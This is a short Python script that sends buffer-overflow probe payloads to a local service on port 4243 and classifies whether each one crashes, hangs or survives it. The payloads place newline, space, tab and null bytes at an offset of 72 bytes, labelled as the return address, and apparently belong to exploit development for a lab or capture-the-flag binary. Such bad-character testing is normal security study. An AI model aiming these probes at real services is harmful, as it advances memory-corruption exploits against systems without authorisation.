import socket, sys
def send(payload):
    s=socket.socket(); s.settimeout(0.35); s.connect(("127.0.0.1",4243))
    try: s.recv(4096)
    except: pass
    try: s.sendall(payload)
    except: pass
    out=b""
    try:
        while True:
            d=s.recv(4096)
            if not d: break
            out+=d
    except socket.timeout: out+=b"<T>"
    except: pass
    s.close()
    if b"<T>" in out: return "HANG"
    if b"unauthorized" in out: return "SURVIVE"
    if b"Input received" in out: return "crash"
    return "other:"+repr(out[:50])
tests = {
 "72A":                 b"A"*72,
 "newline@ret low":     b"A"*72+b"\x0a"+b"B"*7,
 "space@ret low":       b"A"*72+b"\x20"+b"B"*7,
 "null-first+79A":      b"\x00"+b"A"*79,
 "space-mid(40)+over":  b"A"*40+b"\x20"+b"A"*39,
 "newline-mid(40)+over":b"A"*40+b"\x0a"+b"A"*39,
 "tab@ret low":         b"A"*72+b"\x09"+b"B"*7,
}
for k,p in tests.items():
    print("%-22s (%3d B) -> %s"%(k,len(p),send(p))); sys.stdout.flush()
